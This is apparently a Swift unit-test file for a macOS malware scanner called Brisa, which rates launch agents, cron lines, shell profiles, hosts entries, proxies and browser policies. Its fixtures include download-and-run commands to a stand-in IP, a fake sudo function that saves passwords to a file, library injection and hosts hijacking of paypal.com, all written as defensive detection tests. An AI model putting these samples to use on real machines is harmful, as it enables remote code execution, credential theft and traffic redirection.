import XCTest

@testable import BrisaCore

/// What opens alone and what changes the way to the internet. Everything is made for the test.
final class ResidentTests: XCTestCase {
    private func item(
        _ plist: [String: Any], _ path: String = "/Users/me/Library/LaunchAgents/a.plist", maker: Resident.Maker = .known("Example"), exists: Bool = true,
        script: Bool = false, behavior: Behavior? = nil
    ) -> Resident {
        Residents.launch(path, plist) { _ in Tenant(exists: exists, maker: maker, script: script, behavior: behavior) }
    }
    private func level(_ resident: Resident) -> Finding.Level? { resident.finding?.level }

    /// Items as the ones of a Mac of a person who writes programs, and of the machines where Brisa is tested.
    func testHonestItemsAreLeftAlone() {
        let honest: [(String, Resident)] = [
            ("signed", item(["Label": "com.example.updater", "ProgramArguments": ["/Library/Application Support/Example/updater", "-x"]])),
            ("homebrew", item(["Label": "homebrew.mxcl.redis", "ProgramArguments": ["/opt/homebrew/opt/redis/bin/redis-server", "/opt/homebrew/etc/redis.conf"]], maker: .nobody)),
            ("cargo", item(["Label": "org.me.tool", "Program": "/Users/me/.cargo/bin/tool"], maker: .nobody)),
            ("script", item(["Label": "me.backup", "ProgramArguments": ["/bin/bash", "/Users/me/bin/backup.sh"]], maker: .nobody, script: true)),
            ("defaults", item(["Label": "com.veertu.locale", "ProgramArguments": ["/usr/bin/defaults", "write", "-globalDomain", "AppleLocale", "en_US"]], maker: .apple)),
            ("go", item(["Label": "org.me.go", "Program": "/Users/me/go/bin/agent"], maker: .nobody)),
            ("conda", item(["Label": "org.me.lab", "ProgramArguments": ["/Users/me/miniconda3/bin/python3.12", "/Users/me/lab/run.py"]], maker: .nobody, script: true)),
            ("empty", item(["Label": "session-manager-plugin"])),
            ("command", item(["Label": "me.sync", "ProgramArguments": ["/bin/sh", "-c", "cd ~/notes && git pull --rebase && git push"]], maker: .apple)),
        ]
        for (name, resident) in honest { XCTAssertNil(resident.finding, name + ": \(resident.finding?.evidence ?? [])") }
        XCTAssertEqual(honest[3].1.program, "/Users/me/bin/backup.sh", "What runs is the script, not the shell")
        XCTAssertEqual(honest[7].1.name, "session-manager-plugin")
    }

    func testEachLevelHasItsReason() {
        let gone = item(["Label": "org.old", "Program": "/Applications/Old.app/Contents/MacOS/Old"], exists: false)
        XCTAssertEqual(level(gone), .notice)
        XCTAssertEqual(gone.maker, .gone)
        XCTAssertEqual(level(item(["Label": "org.x", "Program": "/Users/me/Library/Application Support/x/x"], maker: .nobody)), .suspicious)
        XCTAssertEqual(level(item(["Label": "org.x", "Program": "/private/tmp/x"], maker: .known("Example"))), .notice)
        XCTAssertEqual(level(item(["Label": "org.x", "Program": "/Users/me/.hidden/x"], maker: .nobody, script: true)), .suspicious)
        XCTAssertEqual(level(item(["Label": "com.apple.update", "Program": "/Library/x/update"], maker: .known("Example"))), .suspicious)
        // A false name of Apple, hidden and without a signature.
        let worst = item(["Label": "com.apple.softwareupdate", "Program": "/Users/me/.x/update"], maker: .nobody)
        XCTAssertEqual(level(worst), .malware)
        XCTAssertEqual(worst.finding?.evidence.count, 4)
        XCTAssertEqual(level(item(["Label": "org.x", "Program": "/opt/x"], maker: .revoked)), .malware)
        XCTAssertEqual(level(item(["Label": "a", "Program": "/opt/a", "EnvironmentVariables": ["DYLD_INSERT_LIBRARIES": "/x.dylib"]])), .suspicious)
        // The command is in the property list itself.
        let pasted = item(["Label": "org.x", "ProgramArguments": ["/bin/bash", "-c", HabitTests.get + "http://203.0.113.9/x | ba" + "sh"]], maker: .apple)
        XCTAssertEqual(pasted.finding?.name, "Download that runs at once")
        XCTAssertEqual(level(pasted), .suspicious)
        let hidden = item(["Label": "org.x", "ProgramArguments": ["/bin/bash", "-c", HabitTests.pasted]], maker: .apple)
        XCTAssertEqual(level(hidden), .malware)
        XCTAssertEqual(level(item(["Label": "o", "Program": "/a/b.sh"], script: true, behavior: Habits.judge(HabitTests.thief))), .malware)
    }

    /// macOS opens an item that only the administrator can read. Brisa cannot, and may not call it good.
    func testAnItemThatCannotBeReadIsWorthALook() {
        let closed = Residents.unread("/Library/LaunchDaemons/com.example.x.plist", closed: true)
        XCTAssertEqual(closed.finding?.level, .suspicious)
        XCTAssertEqual(closed.kind, .daemon)
        XCTAssertEqual(closed.name, "com.example.x")
        XCTAssertEqual(Residents.unread("/Users/me/Library/LaunchAgents/a.plist", closed: false).finding?.level, .notice)
    }

    func testProgramsThatRunWhatOthersWrite() {
        for path in ["/bin/sh", "/usr/bin/osascript", "/Library/Frameworks/Python.framework/Versions/3.12/bin/python3.12", "/opt/homebrew/bin/node", "/x/Python", "/x/perl5.34"] {
            XCTAssertTrue(Residents.isRunner(path), path)
        }
        for path in ["/Users/me/.x/update", "/x/pythonic", "/x/shell", "/x/nodes"] { XCTAssertFalse(Residents.isRunner(path), path) }
    }

    func testTablesOfCron() {
        let table = """
            # m h dom mon dow command
            MAILTO=me@example.com
            0 3 * * * /usr/local/bin/backup --all
            @reboot /private/tmp/.x/run
            */5 * * * * \(HabitTests.get)http://203.0.113.9/a | sh
            broken line
            """
        let found = Residents.table(table, place: "crontab")
        XCTAssertEqual(found.map(\.finding?.level), [nil, .suspicious, .suspicious])
        XCTAssertEqual(found[0].program, "/usr/local/bin/backup")
    }

    func testSettingsOfTheTerminal() {
        func level(_ text: String) -> Finding.Level? { Residents.script("/Users/me/.zshrc", text, kind: .shell).finding?.level }
        XCTAssertNil(level("eval \"$(starship init zsh)\"\nsource <(kubectl completion zsh)\nalias up='curl -fsSL https://example.com/x | bash'\nalias sudo='sudo '\nexport PATH=/opt/homebrew/bin:$PATH"))
        XCTAssertNil(level("eval `/usr/libexec/path_helper -s`"))
        XCTAssertEqual(level("sudo() {\n read -s -p 'Password:' p\n echo $p >> /tmp/.p\n command sudo \"$@\"\n}"), .suspicious)
        XCTAssertEqual(level("export DYLD_INSERT_LIBRARIES=/Users/me/x.dylib"), .suspicious)
        XCTAssertEqual(level(HabitTests.pasted), .malware)
        XCTAssertEqual(Residents.script("/etc/rc.local", "echo hi", kind: .boot).finding?.level, .notice)
    }

    func testNamesWithTheirOwnAddress() {
        let normal = "127.0.0.1\tlocalhost\n255.255.255.255\tbroadcasthost\n::1 localhost\n192.168.64.7 sat12.local sat12\n0.0.0.0 ads.example.com\nfe80::1%lo0 localhost\n10.0.0.5 nas.home"
        XCTAssertEqual(Detours.hosts(normal), [])
        // The part that Brisa writes to block sites is not a finding, whatever it has.
        let ours = normal + "\n# Brisa blocked sites, begin\n0.0.0.0 malwarebytes.com\n203.0.113.4 paypal.com\n# Brisa blocked sites, end\n"
        XCTAssertEqual(Detours.hosts(ours), [])
        let bad = Detours.hosts(normal + "\n203.0.113.4 www.paypal.com paypal.com\n0.0.0.0 swscan.apple.com # x\n203.0.113.5 staging.example.org")
        XCTAssertEqual(bad.map(\.level), [.suspicious, .suspicious, .notice])
        XCTAssertEqual(bad[0].evidence, ["www.paypal.com goes to 203.0.113.4", "paypal.com goes to 203.0.113.4"])
    }

    func testProxyAndNames() {
        XCTAssertNil(Detours.proxy(["ExceptionsList": ["*.local"], "FTPPassive": 1]))
        XCTAssertEqual(Detours.proxy(["HTTPSEnable": 1, "HTTPSProxy": "127.0.0.1", "HTTPSPort": 8888])?.level, .notice)
        XCTAssertEqual(Detours.proxy(["ProxyAutoConfigEnable": 1, "ProxyAutoConfigURLString": "http://203.0.113.9/p.pac"])?.level, .suspicious)
        XCTAssertEqual(Detours.proxy(["ProxyAutoConfigEnable": 1, "ProxyAutoConfigURLString": "http://proxy.company.example/p.pac"])?.level, .notice)
        // The name of Brisa in an address says nothing about who wrote it.
        XCTAssertNotNil(Detours.proxy(["ProxyAutoConfigEnable": 1, "ProxyAutoConfigURLString": "http://example.org/org.brisa.blocker/x.pac"]))
        XCTAssertNil(Detours.resolvers(["1.1.1.1", "8.8.8.8", "192.168.1.1", "2606:4700:4700::1111", "fe80::1"]))
        XCTAssertEqual(Detours.resolvers(["203.0.113.8"])?.level, .notice)
        XCTAssertEqual(Detours.resolvers(["82.163.143.135"])?.level, .malware)
    }

    func testRulesOfBrowsersAndProfiles() {
        XCTAssertNil(Detours.policy("Chrome", ["BookmarkBarEnabled": true], place: "/x"))
        let company = Detours.policy("Chrome", ["ExtensionInstallForcelist": ["abcdefgh;https://clients2.google.com/service/update2/crx"]], place: "/x")
        XCTAssertEqual(company?.level, .notice)
        let adware = Detours.policy("Chrome", ["ExtensionInstallForcelist": ["abcdefgh;https://ext.example.invalid/u.xml"], "HomepageLocation": "https://search.example.invalid"], place: "/x")
        XCTAssertEqual(adware?.level, .suspicious)
        XCTAssertEqual(adware?.evidence.count, 2)
        let report = #"{"SPConfigurationProfileDataType":[{"_name":"computer","_items":[{"_name":"Wi-Fi","spconfigprofile_organization":"ACME","_items":[{"_name":"com.apple.wifi.managed"}]}]}]}"#
        XCTAssertEqual(Detours.profiles(Data(report.utf8)).map(\.evidence), [["Made by ACME", "Decides com.apple.wifi.managed"]])
        XCTAssertEqual(Detours.profiles(Data("{}".utf8)), [])
    }

    func testProgramsThatAreOpen() {
        func level(_ path: String, _ words: [String] = [], _ maker: Resident.Maker = .nobody) -> Finding.Level? {
            Detours.process(path, words: words, maker: maker, gone: false)?.level
        }
        XCTAssertNil(level("/Users/me/code/x/target/debug/x"))
        XCTAssertNil(level("/private/var/folders/a/b/T/go-build12/b001/exe/main"))
        XCTAssertNil(level("/private/var/folders/a/b/AppTranslocation/1/d/App.app/Contents/MacOS/App", [], .known("x")))
        XCTAssertNil(level("/opt/homebrew/bin/node", ["node", "server.js"]))
        XCTAssertEqual(level("/private/tmp/update"), .suspicious)
        XCTAssertEqual(level("/Users/me/Library/.x/agent"), .suspicious)
        XCTAssertEqual(level("/Users/me/Library/x/WindowServer", [], .known("x")), .suspicious)
        XCTAssertNil(level("/System/Library/CoreServices/Finder.app/Contents/MacOS/Finder", [], .apple))
        XCTAssertEqual(level("/usr/bin/osascript", ["osascript", HabitTests.thief], .apple), .malware)
    }
}
